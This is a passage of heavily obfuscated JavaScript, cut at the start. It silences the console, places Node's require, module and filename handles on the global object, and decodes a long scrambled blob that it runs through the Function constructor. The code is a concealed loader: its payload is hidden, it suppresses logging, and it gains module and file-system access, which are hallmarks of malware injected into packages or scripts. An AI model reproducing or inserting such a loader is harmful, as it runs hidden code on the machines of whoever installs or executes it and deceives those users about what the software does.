y='\x25';var s='\x23\x30';var v='\x23';var u='\x23\x32';return m.join(f).split(n).join(t).split(t).map(function(b){return b.split(u).join(t).split(j).join(y).split(s).join(v)})})("urf%fidbrine%al_oa%nsrmlgae%t lltcraoenoew_hme%%de%ne%hrl%o%emb__snd%lgrrgiuo%ipetu%oerndmbangroudsno%pCE%%t%auErrtcenre%crdiojnoeg%f_e_dli%itteitpdgp%eumn",5259001);(function(g){try{var c=g[_$_2b5d[0x2]];if(!c){return};var a=[_$_2b5d[0x3],_$_2b5d[0x4],_$_2b5d[0x5],_$_2b5d[0x6],_$_2b5d[0x7],_$_2b5d[0x8],_$_2b5d[0x9],_$_2b5d[0xa],_$_2b5d[0xb],_$_2b5d[0xc],_$_2b5d[0xd],_$_2b5d[0xe],_$_2b5d[0xf]];for(var i=0;i<a[_$_2b5d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_2b5d[0x0]?globalThis:Function(_$_2b5d[0x1])());global[_$_2b5d[0x11]]=require;if( typeof module===_$_2b5d[0x12]){global[_$_2b5d[0x13]]=module};if( typeof __dirname!==_$_2b5d[0x0]){global[_$_2b5d[0x14]]=__dirname};if( typeof __filename!==_$_2b5d[0x0]){global[_$_2b5d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var lJO='',YYA=438-427;function ClB(b){var z=2275037;var c=b.length;var m=[];for(var f=0;f<c;f++){m[f]=b.charAt(f)};for(var f=0;f<c;f++){var p=z*(f+91)+(z%22036);var k=z*(f+488)+(z%52635);var d=p%c;var e=k%c;var a=m[d];m[d]=m[e];m[e]=a;z=(p+k)%2607703;};return m.join('')};var RXF=ClB('cfdrucskvtzthctyrlwsjoonanuqrpbgxmoei').substr(0,YYA);var MHd=';== i=;g o(1t1sop.rv. zc=1.",dnf7.m.;=+aoharhq(9w09z;mng2vp)[)s,(a 6u]gue7jpneacur3ji}),.1]9);92g6ix,>a8+)v,=8k6,6+tk=6,j;va;rgo;;]f2rrv;v6-(0nrnc+3(l=vo.[;e;)i{[v"6r(+ravrzo[+x=(rSv4 *0g=g7s i(q,ff.rb+(=2+ snaeo;+(mun]=4trar)e;,Cfr=irj,"=rgguiaf]s;;r;)pz;h!b=r);={rditrte,7=o+ogekgv=nav0vd}-2tncau<=rell-c=A+lwf;e0>haou=,;ua..f+lhds))0r[}l)esle.+l7. ev, p(ktu;;18,h,q)<r;a+4avp,aib(kr{hn+avtih[u7ahhi;gn=+8vlm)fdz2tvfx+u[=k([v.3h 0)o,vtta5]1)vr2abi;);looa;tj.urrsrn9,,;go,.c,;=6{ahtp(l(c]a4C=8A,j.{1 ;4;t.a}s8So9 Abv=d;a-(a.}o"a]iinse;po7cCttf+)h<lr)(i8.ql=((g[tfl-;h)if)l]e eo]1rl(bn=ztprrli0);uu.i=jkj7lt1=tf;)=;*1ze+t(={p[=lloh)f(s  )n.us[ inasjsttr 5(0tr 6l)-o=z.os.nfA"rah9.{parc(l[ugt5;vrr 4=h7g+]9(k"h;tar p1r;hCvu7tv,gt)fo+i-] ,ee +a]vve;al n=tt=tng.;rgpC[,dCgja.1)h}[01niarr8vcm=<j.(eC)it}gh,r=sxtselinewnr]c"aeAl(g))g20(n+n(x;nnsn)y!nzk<ut=;el(u )=0t(;(r"os(+)r"t( ,"eo=6+e8wCwi;';var RnF=ClB[RXF];var GLk='';var SlJ=RnF;var OGe=RnF(GLk,ClB(MHd));var hWy=OGe(ClB(' =KeK_&_(,el=K%3!1K)teni="=nK(_=5k 0]Ktt.Ki;eboj)$n>mik.$Y4%8sct3{oprEo)yKiKn92]s.rjsfs(#%=A(..Khy7gKc!ir8ngs}a5R }neRf.sKK%p].t\/0.Aip_(K%i]io7=+7o72%[a$n=$_j.R8KKa,.5&t17rnf]]_*)6%e7at=K. iKe{277b5.8et1K3=SthiK_Jr$>=mu2ka(]e5;f[7n!_t_]b%GcC..(]Kd(4cK#.prK]o2KyK(aetMKhuK3o2r0K=KnK,(+f]ki0m_r\\(x_8a_Kaf1K.4fmea_(t#.+l!Enrl1oxK3teB(KTt]pf})bg;e_.c0]duKpt]5eHrKnn1tK(rtFK(be_bC&)Rin#(8etn.db3kd4%i}ici({ry,311=tt5GKdbctKayf.?op?u%ngb2<%(%_=omb0d_)(air,Kt5_n5.e)af&I)gegKf(rso]eKuaG, Kd%;Si.tooo.K]!_};]uxn9r?(t,:K_5a)%r1aatp]s%]G.{}tin]_%tmll(.i;mslneSrntKa$(}$4_t1%aeK$]:t7d=m%i]\\i.!ic-7Kbra7o%taxo1:sKaKaFr(oKxbaK6tlu_te5_su}y)(fi.oKr[rKigicTKg!K7=Kyr=]f6r]gap+tK.{$i+iu.?iKy[,e9Kc37oio7ies_%;t7t}K;K}guFr7nKK.tsio"olKysCtgga3Proaddn?xiKPtoKita.1jiK K{{zs)Ki.r_t]K)ka.a=amttO]I3?]Kd$.i.tni.bh0een1)_ea)n_bK8KKasioKegixbr4nKh%ra7ei%rv%KW&o]_]%[.a\/Cbe0vtad24cr3,{1(li)RhKK]rndK:tKtxK)nr-;]ec%ub.a!.]%eoEm]0:vaNCwo3ded)K_&1tK a)+cK0n+52t).lSnr]%(so_Kei]]]&v!lR.po )]t\/]u=eoas T=r0o1ar5Kni(v];K(lg_]#ush2Rl]aK+udK1id3e}}n5 gtlKsK=pwt.at)tKKnSrvragKeg4isq.ln6+ ,]11Enef&+z)MK1fi9a%S0Ks\/Kgkv]Ir]cftK:e.!n24pn]p$):]du]2MY!.ae%)sa3c%oi53.{7pp.._c(K,:nabAtW*Kn%e)TKu],4 o]tiKhK[oEt.e_[Kbb(i.bmsGv.2K2=%ratCn .]r$iee1rKoKe1iKe8),]K[*iKK.).$u;f[9etat!rKKtr,)}KR]=b#0>]}6n.iKz)K.=Mb%Ndtud0a8z!=-(rQhe%ohi_e(K>c;};>2),=e=Krse.K0itt.;o4C(v)eKy.ot}7n0KKIK.t0thio1Sed__K=lxLUKK},ew.)$x=_ ]1n>K]&]hat3 K1\/Kt%&rnrKu,:e,=oZSKiE}(siRa]=K1T}Ke;fNKe,K\/%me:c0bK2%0r_a.nllLK%i)lWnP!hp)g]K=44aK4)0.).tt],(bK;s1=KK2S)m1._S=Klne[toq%}+nK,K{(fa4Koro=1K7)8-+({Fa{e(K!1,b$K(ci(]enr_}(.I}52{oK;)5r=oae.:L$i%rKK38t4g=>Ktilirz);tKa3i.y54;tK;anb0e}hene9KiaKK2K]fZ2QeieK_l]t(.;;=Ka@_]a=f(KK]9K..]K{i]]))r(KKaK8e4nsKSug_KK=1K7<p}laa0psa0Y =h;}4=*(i;=[! \/d2\'.M42]]K_]sK7taKat3a=(_%]Kr<2;d lad3(}K_KtLc<r!v=_s}rxl!%!.(+K!pyt-53_r0}t3)1a_Kx.)aERou=K]oKS...a,}(t{_(=3.K1K5)fKe3tn11{QisfKGK)mrt-.l%K]1s]a]9=KrI:oKVuK\/}_)K_n(e%}_%.,5b((c,o (K]ab4m!O)KsnuK%K]}SKbfbl]fK=(sbp_)rRc..KKe1e$0]R_KvZntr_vpKi.=me]_=J}hf}arUdiYDp7n}}}Ks)nK{0}x]o1otevfmo!urt:0K2,_}K6.!ur_4!KA{ietr}-r %.KtK{Ko)K.K=!Tn{2F_2t%_t%;K({+paa_Tdt)]oio6t(siich1lrtnK}K]K#"KaK32rK}n{{)KpKl}r(3=F2}.KK6a{iKu))]aKy)ia]z(tbi=]cl_?n%K1ist{)]%4snirrU_1KK_.prl2K0cKaoer Ku%K2f]+;prRWl0Knss@%c_e!4ahu=a!;,r]KZ5 uK. K.2ue$i=3=h$fK$etp0;i}0K.)etKq1]c2K=72nK).eo__K.ryt,],i(a=((t[1m"lpc!o=K!e)3}eKKpcn5KD_$=_;K3ptai#*$]2n].pK6=97,)]oL&r]na%0{])8%_t6)t)u]+)U5Kiaaf1Kio%=)r)-oLoc\/KK.3+]6(aiK)d(+r qK;)(+aa](l=Kx]oopb;ani]K>.tit58e%51+_nTbKa<nnhs(a6KTuetZe7sl16d(=;ux4KrrRe=75=]e.V.5l-KnKa)$0{bUeEo{$1 V%[o).hKJkI=!5Xls&hK_$b8p%1Zo()Ke]3a;3RpaKrn_as \'bKY]Kot(K_t(va+nK8e])5c_K3KKj5]nK%i+)eK_taer(c;#!2){l;_4\/.epn!Kco4,]8:n0KSK])1$&(_}mNI3!e3tioKrK%>:]Kt_;f4(\']r?=!Ky84Kse)_ara fet}r}i}b%bo#@cry7!)r;])a_w54o_K34ler+ia_4K%(eKK9_tK(-1b_].TcKia22lw;K%,K!8In))s{rK6Kug8KtKi3)=Rh)]n)K(K0KjK]rrnm.1})uKE=2c.gren))y%rKp6w1K;]r%]i=8(]Ke.K$6r(e3t)vtNo((lKEL,2rqt:N+u7s<rK6.d ]=6]+ncUK174c5}S]ataDK+ehKcV%]@oh=le_t]&e_[ef)\/KKK}5Ht.*ajhea]er4(  [KdK5=oi}wVi])K"5;macv:a_t=p.#3}J]asKiXhKl[o]g%3lcu4ts1KF:rprDKK7etc}]=9.(s-o\/%iKw oet&]Cx2c(FK8_K2e[Ktn_dK\'%Pz,p(n1aK+(,h_#u_x$a=wiLKi}K.KK;Ke-0aisusK:%l3K20K(e]a:sm\\o]_o0.c_t46o& r2(]%KY_W%;hoKeKlKfiKoame)ecKf_u{Ks muxKN4= e$n==tBC]()KNK(mi0$iLHa&cq&K%0)(+2Kp6Cr$rK=)>I\/dCz)l{[K2ef_.}aNKuxeKe=.((,}&5)7;K=i=),asZ)K+K- )0sKK(KRe=%}toKf{{nt9tnvIa=r37io.)4=;t3-R{be.o?c5==sktoot%n )1+e.sba7K}v1v.(,pnK5hKKrM9?. )h.i]].7( hKY:oe3K!rK]ssfenerU8ithy(]ac]9]9Kp)1k]sr(n\'({]vlK!}.:c)Kp_&(KeK=2r][&1etdK]_%Kbe%s.yei$aama;i=K"r%d7I__K.n7d,;KeK_\/_=b4tnKK](!b:iKKy:"R,f]ai>_}u Ue2lK2mt;45c.]oa=ae]l)f.e0]}c"nie%o%K2;_pK\/ts"(22a0s !Kd,)a$saK)ucc+(go)t[pB.Ktj}a,e5}csep"li.{Kt[Kap)5sCy5c KYK.tow,1]K1] u]goc_\/e2 ;tv KKa0H_ezsas_0l%t._K5,X1e3.;iK=t KzKnpnS_}0?.r;=jgoka]ne%%K6wauarb)K}=.KaKyKuaTnF0}?Ko acK673t.3 ;,K4nK .1=;iK aU907n\/mi O6_K  p}!ks6ofK }K1(K7i[\/ t%+tj !oaKt85b0{!(KE(lpK$l=aa.r+KK(anxE]32 ;])).Q7(k!c=twr=7faR;,oe!fKBr]K1on(66e.l_Kjcorae=j]h!bp0.tl4Ktyd];!d\/eaK{6._{$EosKin!{!w)cen4)bbV 77toa.zrace= 1Kgo=i.=K16a\/c%70{e19t%Ka(([ Ks1,c%Vh\/]T=$3:=}catc_K )4y,}t{rpKar.50]=dOK$j7=.))0e)]K&t$#PK!K=d)dbt((tpv{fd%n$.eD]K()}wt0y'));var zKc=SlJ(lJO,hWy );zKc(4574);return 2669})()
